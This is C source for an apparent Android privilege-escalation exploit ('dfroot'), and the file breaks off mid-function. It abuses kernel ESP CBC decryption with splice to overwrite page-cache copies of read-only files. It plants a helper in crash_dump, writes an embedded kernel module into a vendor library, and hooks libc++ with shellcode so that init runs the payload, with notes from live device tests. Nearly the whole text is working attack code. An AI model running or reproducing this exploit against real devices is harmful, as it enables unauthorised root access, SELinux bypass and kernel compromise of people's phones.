#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <sys/system_properties.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include "aes256.h"
#include "ko_select.h"

#define eos(s) (s + strlen(s))

#if defined(__aarch64__)
static const char kCrashDump[] = "/apex/com.android.runtime/bin/crash_dump64";
#else
/* armv8l: 32-bit userspace, so the bridge binary and hook libs are 32-bit. */
static const char kCrashDump[] = "/apex/com.android.runtime/bin/crash_dump32";
#endif
static char    *libcxx_ko_target;

static int      g_encap_port;
static int      g_sender_port;
static uint32_t g_spi;
static uint8_t  g_aes_key[32];
static uint32_t g_seq = 1;
static size_t   g_ko_len;    /* embedded module size, set by patch_ko() */
static char    *g_ko_patched; /* padded ko bytes, kept for re-patching */
static size_t   g_ko_padded;
static char    *g_ko_orig;    /* original vendor bytes, restored by cleanup() */
static char    *g_cd_orig;    /* original crash_dump bytes, restored by cleanup() */
static size_t   g_cd_padded;
static char    *g_helper_data;   /* padded splicehelper blob, for re-lands */
static size_t   g_helper_padded;
/* Page-cache patches decay (clean, reclaimable pages), so the poll loop
 * re-lands them continuously; silence the per-block success spam then. */
static int      g_quiet;
/* While a ko re-land storms through ~844 helper spawns (~2 s), re-land the
 * hook pages every few blocks - the storm's memory pressure decays them
 * within ~500 ms and the next hook caller would execute garbage. */
static void   (*g_poke_fn)(void);
/* When set, patch_file_cbc snapshots the pre-patch bytes of this path
 * (block by block) into g_orig_save - used to restore the ko in cleanup(). */
static char    *g_orig_save;
static const char *g_orig_path;
struct PatchRestore {
    const char *lib;
    uint64_t    tramp_aligned;
    uint8_t     tramp_orig[16];
    /* The patched 16-byte trampoline as written - re-landed verbatim by
     * the poll loop below (page-cache patches decay, see re_patch). */
    uint8_t     tramp_blk[16];
    uint64_t    shell_off;
    uint32_t    shell_padded;
    /* 32-bit ARM + Thumb shellcode blobs are ~1 KB each after pad16; the
     * restore buffer holds the original cave content for exactly one hook.
     * shell_patched holds the patched bytes for the same reason. */
    char        shell_orig[2048];
    char        shell_patched[2048];
    int         valid;
};

static struct PatchRestore g_libcxx_r;

/* IV = AES256_ECB_DEC(key, old_content) XOR desired
 * When kernel CBC-decrypts: plaintext = AES_DEC(key, ciphertext) XOR IV
 *   = AES_DEC(key, old_content) XOR IV
 *   = AES_DEC(key, old_content) XOR (AES_DEC(key, old_content) XOR desired)
 *   = desired
 */
static void compute_iv(const uint8_t old_content[16], const uint8_t desired[16], uint8_t iv[16]) {
    uint8_t dec[16];
    aes256_ecb_decrypt(g_aes_key, old_content, dec);
    for (int i = 0; i < 16; i++)
        iv[i] = dec[i] ^ desired[i];
}

/* vfork + exec crash_dump64 (splicehelper); dup2 write_fd onto target_fd in child.
 * Pass mode="r" for read-splice (16 bytes of file content into the pipe),
 * NULL for write-splice (16 bytes of file page into the pipe).
 * Both modes target fd 1: on every SELinux domain transition the kernel
 * replaces fds the new domain lacks open-file perms on — including stdio
 * fds 0/1/2 — with /dev/null (flush_unauthorized_files, hooks.c). fd 1
 * survived every observed transition, fd 0 did not (run 6 exit 3).
 * Returns waitpid status, or -1 if clone fails (already logged).
 */
static int spawn_crash_dump(off64_t offset, int write_fd, int target_fd, const char *mode)
{
    char offstr[24];
    snprintf(offstr, sizeof(offstr), "%ld", (long)offset);
    int pid = (int)syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM, 0, 0, 0, 0);
    if (pid < 0) { printf("vfork failed: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        if (write_fd != target_fd && dup2(write_fd, target_fd) < 0) _exit(1);
        if (mode)
            execl(kCrashDump, "crashdump64", offstr, libcxx_ko_target, mode, NULL);
        else
            execl(kCrashDump, "crashdump64", offstr, libcxx_ko_target, NULL);
        _exit(1);
    }
    int st = 0;
    TEMP_FAILURE_RETRY(waitpid(pid, &st, 0));
    return st;
}

/* Read 16 bytes from vendor file at offset using crash_dump bridge (read mode).
 */
static int read_vendor_content(off64_t offset, uint8_t buf[16]) {
    int rdpipe[2];
    if (pipe(rdpipe) < 0) { printf("pipe failed: %s\n", strerror(errno)); return -1; }

    int status = spawn_crash_dump(offset, rdpipe[1], 1, "r");
    close(rdpipe[1]);
    int n = 0;
    if (status >= 0 && WIFEXITED(status) && WEXITSTATUS(status) == 0)
        n = (int)TEMP_FAILURE_RETRY(read(rdpipe[0], buf, 16));
    close(rdpipe[0]);
    if (status < 0) return -1;
    if (n != 16) {
        if (WIFEXITED(status)) {
            static const char *const exit_meanings[] = {
                [0] = "success",
                [1] = "splice into pipe failed (fd 1 flushed by SELinux transition, or short read)",
                [2] = "legacy: write to fd 0 pipe returned < 16 bytes",
                [3] = "legacy: fd 0 was not a pipe",
            };
            int ec = WEXITSTATUS(status);
            const char *meaning = (ec < 4) ? exit_meanings[ec] : "unknown";
            printf("read_vendor at 0x%lx got %d bytes: %s\n",
                     (long)offset, n, meaning);
        } else if (WIFSIGNALED(status))
            printf("read_vendor at 0x%lx got %d bytes: signal %d\n",
                     (long)offset, n, WTERMSIG(status));
        else
            printf("read_vendor at 0x%lx got %d bytes: status 0x%x\n",
                     (long)offset, n, status);
        return -1;
    }
    return 0;
}

/* Send one CBC write.
 * ESP layout: SPI(4) + Seq(4) + IV(16) + ciphertext==file_page(16) = 40 bytes.
 * use_helper=0: splice file_fd page directly (system file, untrusted_app can open)
 * use_helper=1: exec crash_dump64 (splicehelper splice mode) to put vendor page in pipe
 * sk_send: connected UDP socket, created once by patch_file_cbc and reused across writes.
 */
static int do_one_write_cbc(int pipe_rd, int pipe_wr, int sk_send, int file_fd, off64_t offset,
                            const uint8_t iv[16], int use_helper) {
    uint8_t hdr[24];
    *(uint32_t *)(hdr + 0) = htonl(g_spi);
    *(uint32_t *)(hdr + 4) = htonl(g_seq++);
    memcpy(hdr + 8, iv, 16);

    struct iovec iov = {.iov_base = hdr, .iov_len = 24};
    if (vmsplice(pipe_wr, &iov, 1, SPLICE_F_GIFT) != 24) {
        printf("vmsplice hdr failed: %s\n", strerror(errno)); return -1;
    }

    if (use_helper) {
        int st = spawn_crash_dump(offset, pipe_wr, 1, NULL);
        if (st < 0) return -1;
        if (!(WIFEXITED(st) && WEXITSTATUS(st) == 0)) {
            printf("splice helper failed status=0x%x\n", st);
            return -1;
        }
    } else {
        /* splice() takes a 64-bit offset on 32-bit bionic (off64_t); off_t
         * is only 32 bits there and the pointer types are incompatible. */
        off64_t off = offset;
        if (splice(file_fd, &off, pipe_wr, NULL, 16, SPLICE_F_MOVE) != 16) {
            printf("splice file failed: %s\n", strerror(errno)); return -1;
        }
    }

    ssize_t s = splice(pipe_rd, NULL, sk_send, NULL, 40, 0);
    if (s != 40) { printf("splice pipe->udp: %zd expected 40\n", s); return -1; }
    return 0;
}

/* Patch len bytes of payload into file starting at file offset foff.
 * Writes in 16-byte CBC blocks.
 * For system files (use_helper=0): reads old_content with pread().
 * For vendor files (use_helper=1): reads old_content via crash_dump bridge.
 * len must be a multiple of 16.
 */
static int patch_file_cbc(const char *path, const char *payload, size_t len,
                           off64_t foff, int use_helper) {
    if (len % 16 != 0) {
        printf("patch_file_cbc: len=%zu not multiple of 16\n", len);
        return -1;
    }

    int sk_send = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk_send < 0) { printf("socket failed: %s\n", strerror(errno)); return -1; }
    int opt = 1;
    setsockopt(sk_send, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    struct sockaddr_in src = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_sender_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (bind(sk_send, (struct sockaddr *)&src, sizeof(src)) < 0)
        printf("bind port %d failed: %s\n", g_sender_port, strerror(errno));
    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_encap_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (connect(sk_send, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        printf("connect failed: %s\n", strerror(errno));
        close(sk_send); return -1;
    }

    int file_fd = -1;
    if (!use_helper) {
        file_fd = open(path, O_RDONLY);
        if (file_fd < 0) {
            printf("open %s failed: %s\n", path, strerror(errno));
            close(sk_send); return -1;
        }
    }

    int pfd[2];
    if (pipe(pfd) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        if (!use_helper) close(file_fd);
        close(sk_send);
        return -1;
    }

    int rc = 0;
    for (size_t i = 0; i < len / 16; i++) {
        off64_t off = (off64_t)(foff + i * 16);
        uint8_t old_content[16] = {0};

        if (use_helper) {
            if (read_vendor_content(off, old_content) < 0) {
                rc = -1; break;
            }
        } else {
            if (pread(file_fd, old_content, 16, off) != 16) {
                printf("pread at 0x%lx failed: %s\n", (long)off, strerror(errno));
                rc = -1; break;
            }
        }

        if (g_orig_save && path == g_orig_path)
            memcpy(g_orig_save + i * 16, old_content, 16);
        if (g_poke_fn && (i & 63) == 63) g_poke_fn();

        uint8_t desired[16] = {0};
        memcpy(desired, payload + i * 16, 16);

        uint8_t iv[16];
        compute_iv(old_content, desired, iv);

        if (do_one_write_cbc(pfd[0], pfd[1], sk_send, file_fd, off, iv, use_helper) < 0) {
            printf("write #%zu at 0x%lx failed\n", i, (long)off);
            rc = -1; break;
        }
    }

    close(pfd[0]); close(pfd[1]);
    if (!use_helper) close(file_fd);
    close(sk_send);
    if (rc == 0 && !g_quiet) printf("patched %zu bytes to %s+0x%llx\n", len, path,
           (unsigned long long)foff);
    return rc;
}

/* ---- KO and splicehelper blobs ---- */

extern char libcxx_start[];
extern char libcxx_data[];
extern uint32_t libcxx_len;
extern char libcxx_first_inst_copy[];
extern uint32_t libcxx_ko_target_off;

#if !defined(__aarch64__)
/* 32-bit blobs from libcxx32.S — one ARM-state, one Thumb-state. The
 * hook symbol's st_value bit 0 (reported by elf_parser) picks which one. */
extern char libcxx_arm_start[];
extern char libcxx_arm_data[];
extern uint32_t libcxx_arm_len;
extern char libcxx_arm_first_inst_copy[];
extern uint32_t libcxx_arm_ko_target_off;
extern char libcxx_thumb_start[];
extern char libcxx_thumb_data[];
extern uint32_t libcxx_thumb_len;
extern char libcxx_thumb_first_inst_copy[];
extern uint32_t libcxx_thumb_ko_target_off;
#endif

asm(
    ".section .rodata\n"
    ".global dfroot_ko_12_5_10_start\n.global dfroot_ko_12_5_10_end\n"
    "dfroot_ko_12_5_10_start:\n.incbin \"ko/dfroot-android12-5.10.ko\"\ndfroot_ko_12_5_10_end:\n"
    ".global dfroot_ko_13_5_10_start\n.global dfroot_ko_13_5_10_end\n"
    "dfroot_ko_13_5_10_start:\n.incbin \"ko/dfroot-android13-5.10.ko\"\ndfroot_ko_13_5_10_end:\n"
    ".global dfroot_ko_13_5_15_start\n.global dfroot_ko_13_5_15_end\n"
    "dfroot_ko_13_5_15_start:\n.incbin \"ko/dfroot-android13-5.15.ko\"\ndfroot_ko_13_5_15_end:\n"
    ".global dfroot_ko_14_5_15_start\n.global dfroot_ko_14_5_15_end\n"
    "dfroot_ko_14_5_15_start:\n.incbin \"ko/dfroot-android14-5.15.ko\"\ndfroot_ko_14_5_15_end:\n"
    ".global dfroot_ko_14_6_1_start\n.global dfroot_ko_14_6_1_end\n"
    "dfroot_ko_14_6_1_start:\n.incbin \"ko/dfroot-android14-6.1.ko\"\ndfroot_ko_14_6_1_end:\n"
    ".global dfroot_ko_15_6_6_start\n.global dfroot_ko_15_6_6_end\n"
    "dfroot_ko_15_6_6_start:\n.incbin \"ko/dfroot-android15-6.6.ko\"\ndfroot_ko_15_6_6_end:\n"
    ".global dfroot_ko_16_6_12_start\n.global dfroot_ko_16_6_12_end\n"
    "dfroot_ko_16_6_12_start:\n.incbin \"ko/dfroot-android16-6.12.ko\"\ndfroot_ko_16_6_12_end:\n"
    ".global dfroot_ko_17_6_18_start\n.global dfroot_ko_17_6_18_end\n"
    "dfroot_ko_17_6_18_start:\n.incbin \"ko/dfroot-android17-6.18.ko\"\ndfroot_ko_17_6_18_end:\n"
);

asm(
    ".section .rodata\n"
    ".global splice_helper_start\n.global splice_helper_end\n"
    "splice_helper_start:\n.incbin \"splicehelper\"\nsplice_helper_end:\n"
);

extern char splice_helper_start[], splice_helper_end[];


/*
 * What the module table is keyed on is the kernel's GKI level - the "androidNN"
 * token in uname -r - not the Android version the user sees. uname is the only
 * authoritative source for it, so it is read first and properties are strictly a
 * fallback for the vendor kernels that drop the token (Oppo among them).
 *
 * Issue 73 asks for ro.build.version.release in that fallback, and it is the
 * right answer to a different question. On the SM-S931B these rows were checked
 * against it reads 17 while the phone boots an android15-6.6 kernel, so feeding
 * 17 in would point at android17-6.18 on a 6.6 device. The vendor key reads 15
 * there, because vendor and boot images move together and the kernel follows
 * them: the vendor-side number is the one that tracks the GKI level. Both are
 * read, the vendor one wins when it is usable, and both are printed - a device
 * that has to be guessed at should at least say what the guess was built from.
 */
static int read_device_versions(int *kmi, int *major, int *minor) {
    struct utsname u;
    char vendor[PROP_VALUE_MAX] = { 0 }, system_release[PROP_VALUE_MAX] = { 0 };
    int v = 0, s = 0;

    if (uname(&u) != 0) return -1;
    if (sscanf(u.release, "%d.%d", major, minor) != 2) return -1;

    const char *m = strstr(u.release, "android");
    if (m) {
        *kmi = atoi(m + strlen("android"));
        return (*kmi > 0) ? 0 : -1;
    }

    /*
     * No token to parse, so the GKI level has to be inferred. Neither property is
     * guaranteed set, numeric or short, so nothing is accepted until a leading
     * integer has actually been read out of it, and __system_property_get is used
     * rather than popen("getprop ...") - there is no reason to fork /system/bin/sh
     * in the middle of the patch sequence to read two constants.
     */
    printf("uname -r is missing the Android version, trying system properties\n");
    __system_property_get("ro.vendor.build.version.release", vendor);
    __system_property_get("ro.build.version.release", system_release);

    if (sscanf(vendor, "%d", &v) != 1 || v <= 0) v = 0;
    if (sscanf(system_release, "%d", &s) != 1 || s <= 0) s = 0;

    printf("  ro.vendor.build.version.release = %s\n", vendor[0] ? vendor : "<unset>");
    printf("  ro.build.version.release        = %s\n",
           system_release[0] ? system_release : "<unset>");

    if (!v && !s) {
        printf("neither property gave a usable Android version\n");
        return -1;
    }
    *kmi = v ? v : s;
    if (v && s && v != s)
        printf("  vendor and system releases disagree, using vendor %d over system %d\n", v, s);
    return 0;
}

/* Pad payload to a multiple of 16 bytes in a heap buffer. Caller must free(). */
static char *pad16(const char *data, size_t len, size_t *out_len) {
    size_t padded = (len + 15) & ~(size_t)15;
    char *buf = calloc(1, padded);
    if (buf) memcpy(buf, data, len);
    *out_len = padded;
    return buf;
}

/* Write splicehelper into crash_dump64 page cache. */
static int patch_helper(void) {
    size_t len;
    char *buf = pad16(splice_helper_start,
                      (size_t)(splice_helper_end - splice_helper_start), &len);
    const char *cd_base = strrchr(kCrashDump, '/');
    cd_base = cd_base ? cd_base + 1 : kCrashDump;
    if (!buf) { printf("patch: %s - pad16 alloc failed\n", cd_base); return -1; }
    /* Keep the padded helper bytes for decay checks + re-lands, and the
     * original file content for cleanup(). */
    if (!g_helper_data || g_helper_padded != len) {
        free(g_helper_data);
        g_helper_data = buf;
        g_helper_padded = len;
    } else {
        memcpy(g_helper_data, buf, len);
        free(buf);
    }
    if (!g_cd_orig) {
        g_cd_orig = malloc(len);
        if (g_cd_orig) {
            int fd = open(kCrashDump, O_RDONLY);
            g_cd_padded = (fd >= 0 &&
                           pread(fd, g_cd_orig, len, 0) == (ssize_t)len) ? len : 0;
            if (fd >= 0) close(fd);
            if (!g_cd_padded) { free(g_cd_orig); g_cd_orig = NULL; }
        }
    }
    if (!g_quiet)
        printf("patch: %s <- splicehelper (%zu bytes)\n", cd_base, len);
    int ret = patch_file_cbc(kCrashDump, g_helper_data, len, 0, 0);
    if (ret) { printf("patch: %s patch failed: %d\n", cd_base, ret); return ret; }

    uint8_t verify[16];
    int vfd = open(kCrashDump, O_RDONLY);
    if (vfd >= 0) {
        ssize_t n = pread(vfd, verify, 16, 16);
        close(vfd);
        if (n == 16 && memcmp(verify, g_helper_data + 16, 16) != 0) {
            printf("patch: crash_dump64 verification failed\n");
            printf("patch: DEVICE NOT VULNERABLE\n");
            return -1;
        }
    }
    return 0;
}

static int patch_ko(void) {
    int kmi = 0, major = 0, minor = 0, candidates = 0, exact = 0;
    if (read_device_versions(&kmi, &major, &minor) != 0) {
        printf("Can't parse kernel version - Non-GKI device? (unsupported)\n"); return 1;
    }
    const struct KoImage *ko = select_ko_image(kmi, major, minor, &candidates, &exact);
    if (!ko) {
        printf("Unsupported kernel %d.%d android %d - no embedded module for it\n",
                 major, minor, kmi); return 1;
    }
    /* Remember the module size so detect_ko_target() can pick a vendor file
     * the splice will actually fit into. */
    g_ko_len = (size_t)(ko->end - ko->start);
    if (!exact)
        printf("android%d is not a module for kernel %d.%d (%d candidate%s) - "
               "taking the nearest one\n",
               kmi, major, minor, candidates, candidates == 1 ? "" : "s");
    printf("Kernel %d.%d android%d -> ", major, minor, kmi);
    printf("Using KMI: android%d-%d.%d\n",
             ko->kmi, ko->kver_major, ko->kver_minor);

    size_t len;
    char *buf = pad16(ko->start, (size_t)(ko->end - ko->start), &len);
    if (!buf) { printf("patch: ko pad16 alloc failed\n"); return -1; }
    printf("patch: %s <- dfroot.ko (%zu bytes)\n", libcxx_ko_target, len);
    /* Snapshot the original vendor bytes block-by-block during the patch
     * (the only read access we get is the helper's, one block per spawn).
     * cleanup() puts them back. */
    free(g_ko_orig);
    g_ko_orig = malloc(len);
    g_orig_save = g_ko_orig;
    g_orig_path = libcxx_ko_target;
    int ret = patch_file_cbc(libcxx_ko_target, buf, len, 0, 1);
    g_orig_save = NULL;
    g_orig_path = NULL;
    if (ret) {
        free(g_ko_orig); g_ko_orig = NULL;   /* partial snapshot: unusable */
        free(buf);
        printf("patch: %s patch failed: %d\n", libcxx_ko_target, ret);
        return ret;
    }
    /* Keep the padded ko for the poll-loop re-patch: its page-cache copy
     * decays within seconds, and insmod must read a complete module. */
    free(g_ko_patched);
    g_ko_patched = buf;
    g_ko_padded  = len;
    return 0;
}

/* Compare n bytes of path at off against want: 0 same, 1 differs, -1 open
 * error (treated as differs so the caller attempts a re-land). */
static int page_differs(const char *path, off64_t off, const char *want, size_t n) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return 1;
    char cur[2048];
    if (n > sizeof(cur)) n = sizeof(cur);
    ssize_t got = pread(fd, cur, n, off);
    close(fd);
    if (got != (ssize_t)n) return 1;
    return memcmp(cur, want, n) != 0;
}

/* Re-land the hook pages if and only if they decayed. A pread check is
 * free; a re-land is one ESP write per 16-byte block. Called every poll
 * tick and (via g_poke_fn) between ko blocks during a re-land storm. */
static void re_land_hook_pages(void) {
    if (!g_libcxx_r.valid) return;
    void (*saved)(void) = g_poke_fn;
    g_poke_fn = NULL;                       /* never recurse */
    int was_quiet = g_quiet;
    g_quiet = 1;
    if (page_differs(g_libcxx_r.lib, (off64_t)g_libcxx_r.shell_off,
                     g_libcxx_r.shell_patched, g_libcxx_r.shell_padded))
        patch_file_cbc(g_libcxx_r.lib, g_libcxx_r.shell_patched,
                       g_libcxx_r.shell_padded, (off64_t)g_libcxx_r.shell_off, 0);
    if (page_differs(g_libcxx_r.lib, (off64_t)g_libcxx_r.tramp_aligned,
                     (char *)g_libcxx_r.tramp_blk, 16))
        patch_file_cbc(g_libcxx_r.lib, (char *)g_libcxx_r.tramp_blk, 16,
                       (off64_t)g_libcxx_r.tramp_aligned, 0);
    g_quiet = was_quiet;
    g_poke_fn = saved;
}

static void cleanup(void) {
    if (g_libcxx_r.valid) {
        printf("\n=== cleanup ===\n");
        printf("restoring trampoline in %s\n", g_libcxx_r.lib);
        patch_file_cbc(g_libcxx_r.lib, (char *)g_libcxx_r.tramp_orig, 16,
                       (size_t)g_libcxx_r.tramp_aligned, 0);
        printf("restoring shellcode in %s\n", g_libcxx_r.lib);
        patch_file_cbc(g_libcxx_r.lib, g_libcxx_r.shell_orig, g_libcxx_r.shell_padded,
                       (size_t)g_libcxx_r.shell_off, 0);
    }
    /* The spliced helper breaks tombstones and the glued ko breaks nothing,
     * but leave the device as we found it. Ko first (its restore still
     * needs the spliced helper), crash_dump32 last. */
    if (g_ko_orig) {
        g_quiet = 1;
        patch_file_cbc(libcxx_ko_target, g_ko_orig, g_ko_padded, 0, 1);
        g_quiet = 0;
        printf("restored %s\n", libcxx_ko_target);
    }
    if (g_cd_orig) {
        g_quiet = 1;
        patch_file_cbc(kCrashDump, g_cd_orig, g_cd_padded, 0, 0);
        g_quiet = 0;
        printf("restored %s\n", kCrashDump);
    }
}

int find_hook_target(const char *lib, const char *sym,
                     uint64_t *hook, uint64_t *payload, uint32_t *first_insn,
                     size_t shellcode_size, int *is_thumb);

/* One hookable shellcode blob. 64-bit builds have a single AArch64 entry;
 * 32-bit builds carry an ARM-state and a Thumb-state blob and pick one by
 * the hook symbol's st_value bit 0. */
struct HookShell {
    char       *data;             /* blob base (what gets spliced in)      */
    uint32_t    len;              /* blob length in bytes                  */
    char       *start;            /* code entry (after the data block)     */
    char       *first_inst_copy;  /* 4-byte prologue pad near the end      */
};

/* Diagnostic: verify that bytes we patched into the file are actually
 * visible in OUR process's memory view of the lib. The 32-bit linker
 * zero-extends segment tails per-process (memset on MAP_PRIVATE), which
 * can make page-cache patches invisible in already-loaded processes —
 * this settles visibility live instead of guessing. */
static void selfmap_check(const char *tag, const char *lib, uint64_t file_off)
{
    FILE *mf = fopen("/proc/self/maps", "r");
    if (!mf) return;
    char line[512];
    while (fgets(line, sizeof(line), mf)) {
        unsigned long start, end, off;
        char perms[8];
        if (sscanf(line, "%lx-%lx %7s %lx", &start, &end, perms, &off) != 4)
            continue;
        if (!strchr(perms, 'x') || !strstr(line, lib)) continue;
        if (file_off < off || file_off >= off + (end - start)) continue;
        uint64_t vaddr = start + (file_off - off);
        int mfd = open("/proc/self/mem", O_RDONLY);
        if (mfd < 0) { printf("selfmap %s: open /proc/self/mem failed\n", tag); break; }
        uint8_t mem[16] = {0};
        ssize_t n = pread64(mfd, mem, sizeof(mem), (off64_t)vaddr);
        close(mfd);
        printf("selfmap %s: file+%llx -> vaddr %llx read %zd:", tag,
               (unsigned long long)file_off, (unsigned long long)vaddr, n);
        for (ssize_t i = 0; i < n; i++) printf(" %02x", mem[i]);
        printf("\n");
        break;
    }
    fclose(mf);
}

static int patch_hook(const char *lib, const char *sym,
                      const struct HookShell *shells, int nshells,
                      struct PatchRestore *restore) {
    /* The cave must hold the biggest blob; the exact blob is chosen after
     * find_hook_target reports the hook site's instruction-set state. */
    size_t max_len = 0;
    for (int i = 0; i < nshells; i++)
        if (shells[i].len > max_len) max_len = shells[i].len;
    size_t max_padded = (max_len + 15u) & ~(size_t)15u;

    uint64_t hook_off, shell_off; uint32_t first_insn; int is_thumb = 0;
    printf("Finding symbol offsets for %s:\n", lib);
    if (find_hook_target(lib, sym, &hook_off, &shell_off, &first_insn,
                         max_padded, &is_thumb)) {
        printf("failed to find offsets for %s\n", lib); return 1;
    }
    const struct HookShell *shell = &shells[nshells > 1 ? (is_thumb ? 1 : 0) : 0];
#if defined(__aarch64__)
    (void)is_thumb;
#endif

    uint32_t start_delta = (uint32_t)(shell->start - shell->data);

    size_t padded; char *buf = pad16(shell->data, shell->len, &padded);
    if (!buf) { printf("patch: %s - pad16 alloc failed\n", lib); return -1; }

    if (padded > sizeof(restore->shell_orig)) {
        printf("shellcode too large to save (%zu)\n", padded);
        free(buf); return -1;
    }
    printf("Found: hook=0x%llx shellcode=0x%llx len=%u%s\n",
           (unsigned long long)hook_off, (unsigned long long)shell_off,
           shell->len, is_thumb ? " (thumb)" : "");

    /* Branch from the hook site to the blob's entry. Encoding depends on
     * the instruction set at the hook site:
     *
     * AArch64  B: imm26 = (to - from) >> 2, PC = insn + 4.
     * ARM32  B (0xEA...): imm24 = (to - (from + 8)) >> 2, PC = insn + 8.
     * Thumb B.W T4 (0xF0009000 scatter): PC = insn + 4, imm is scattered
     *   with S/I1/I2/J1/J2 bits — see the encode below.
     */
    uint32_t hook_insn;
    uint64_t from = hook_off, to = shell_off + start_delta;
#if defined(__aarch64__)
    (void)is_thumb;
    hook_insn = 0x14000000u | (((to - from) >> 2) & 0x3ffffffu);
#else
    if (is_thumb) {
        /* T4: imm32 = SignExtend(S:I1:I2:imm10H:imm11:'0'), a 25-bit field.
         * Mask FIRST: extracting S/I1/I2 straight from the sign-extended
         * offset picks up sign-extension bits for negative distances and
         * encodes a garbage (e.g. -2 instead of -0x20902) branch — found
         * live on grass: init jumped to PC-2, slid through the blob tail
         * into RELRO data and died at 0x0. */
        int64_t off64 = (int64_t)to - (int64_t)(from + 4);
        uint32_t imm = (uint32_t)off64 & 0x01FFFFFFu;
        uint32_t S    = (imm >> 24) & 1;
        uint32_t I1   = (imm >> 23) & 1;
        uint32_t I2   = (imm >> 22) & 1;
        uint32_t imm10H = (imm >> 12) & 0x3ff;
        uint32_t imm11  = (imm >> 1) & 0x7ff;
        uint32_t J1 = (!I1) ^ S, J2 = (!I2) ^ S;
        uint32_t hw1 = 0xF000u | (S << 10) | imm10H;
        uint32_t hw2 = 0x9000u | (J1 << 13) | (J2 << 11) | imm11;
        hook_insn = hw1 | (hw2 << 16);
    } else {
        hook_insn = 0xEA000000u |
            (((uint32_t)((to - (from + 8)) >> 2)) & 0xffffffu);
    }
#endif

    if (first_insn == hook_insn) {
        printf("%s already patched\n", lib); free(buf); return 0;
    }
    /* The last 4 bytes of the blob become the jump back to hook_off+4 —
     * the instruction after the branch we replaced the prologue with.
     * For a 16-bit Thumb prologue the window copy above already replays
     * the halfword the branch destroyed. */
    uint32_t jmpback;
#if defined(__aarch64__)
    jmpback = 0x14000000u |
        (((uint32_t)((hook_off + 4) - (shell_off + shell->len - 4)) >> 2) & 0x3ffffffu);
#else
    if (is_thumb) {
        /* Same T4 scatter as above — mask to the 25-bit field FIRST or the
         * sign-extension bits of a negative distance leak into S/I1/I2 and
         * the encoded branch points somewhere random (this was the init
         * SEGV@0x0 on grass). PC for T4 = insn + 4: the branch sits at
         * shell_off + len - 4, so the byte distance is measured from
         * shell_off + len. Missing that +4 made init resume at
         * hook_off + 8, two instructions past the replayed window (found
         * live on grass: the blob parent path ran clean through dfp4,
         * then init died the moment the blob returned). */
        int64_t off64 = (int64_t)(hook_off + 4) -
                        (int64_t)(shell_off + shell->len);
        uint32_t imm = (uint32_t)off64 & 0x01FFFFFFu;
        uint32_t S    = (imm >> 24) & 1;
        uint32_t I1   = (imm >> 23) & 1;
        uint32_t I2   = (imm >> 22) & 1;
        uint32_t imm10H = (imm >> 12) & 0x3ff;
        uint32_t imm11  = (imm >> 1) & 0x7ff;
        uint32_t J1 = (!I1) ^ S, J2 = (!I2) ^ S;
        jmpback = (0xF000u | (S << 10) | imm10H) |
                  ((uint32_t)(0x9000u | (J1 << 13) | (J2 << 11) | imm11) << 16);
    } else {
        jmpback = 0xEA000000u |
            ((uint32_t)((hook_off + 4) - (shell_off + shell->len - 4)) >> 2 & 0xffffffu);
    }
#endif
    *(uint32_t *)&buf[shell->len - 4] = jmpback;

#if defined(__aarch64__)
    *(uint32_t *)&buf[shell->first_inst_copy - shell->data] = first_insn;
#else
    /* Thumb: first_insn is the full 4-byte window at the hook site. When the
     * prologue is a 16-bit encoding, the 4-byte B.W also destroys the NEXT
     * halfword, so the blob replays the whole window verbatim before the
     * jmpback to hook_off+4. If that next halfword starts a 32-bit encoding
     * it cannot fit in the window - abandon this site and let the caller
     * try the next hook candidate. */
    if (is_thumb && (first_insn & 0xF800u) < 0xE800u &&
        ((first_insn >> 16) & 0xF800u) >= 0xE800u) {
        printf("%s: 16-bit prologue followed by a 32-bit insn - site unusable\n",
               lib);
        free(buf); return 1;
    }
    *(uint32_t *)&buf[shell->first_inst_copy - shell->data] = first_insn;
#endif

    uint64_t aligned = hook_off & ~(uint64_t)15;
    int fd = open(lib, O_RDONLY);
    if (fd < 0) { printf("open %s failed: %s\n", lib, strerror(errno)); free(buf); return -1; }
    int ok = pread(fd, restore->shell_orig, padded,  (off_t)shell_off) == (ssize_t)padded
          && pread(fd, restore->tramp_orig, 16,       (off_t)aligned)  == 16;
    close(fd);
    if (!ok) { printf("pread %s save failed\n", lib); free(buf); return -1; }

    restore->lib           = lib;
    restore->shell_off     = shell_off;
    restore->shell_padded  = (uint32_t)padded;
    restore->tramp_aligned = aligned;
    memcpy(restore->shell_patched, buf, padded);
    restore->valid         = 1;

    printf("patch: %s <- shellcode (%zu bytes)\n", lib, padded);
    int ret = patch_file_cbc(lib, buf, padded, shell_off, 0);
    free(buf);
    if (ret) { printf("patch: %s shellcode patch failed: %d\n", lib, ret); return ret; }
    selfmap_check("shell", lib, shell_off);

    int pos = (int)(hook_off & 15);
    uint8_t blk[16];
    memcpy(blk, restore->tramp_orig, 16);
    memcpy(&blk[pos], &hook_insn, 4);
    memcpy(restore->tramp_blk, blk, 16);
    printf("patch: %s <- trampoline (16 bytes)\n", lib);
    int ret2 = patch_file_cbc(lib, (char *)blk, 16, (off64_t)aligned, 0);
    if (ret2) printf("patch: %s trampoline patch failed: %d\n", lib, ret2);
    else selfmap_check("hook", lib, aligned);
    return ret2;
}

static int createOrphanProcess(void) {
    printf("Triggering hook...\n");
    int pid = fork();
    if (pid < 0) { printf("Failed to create orphan: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
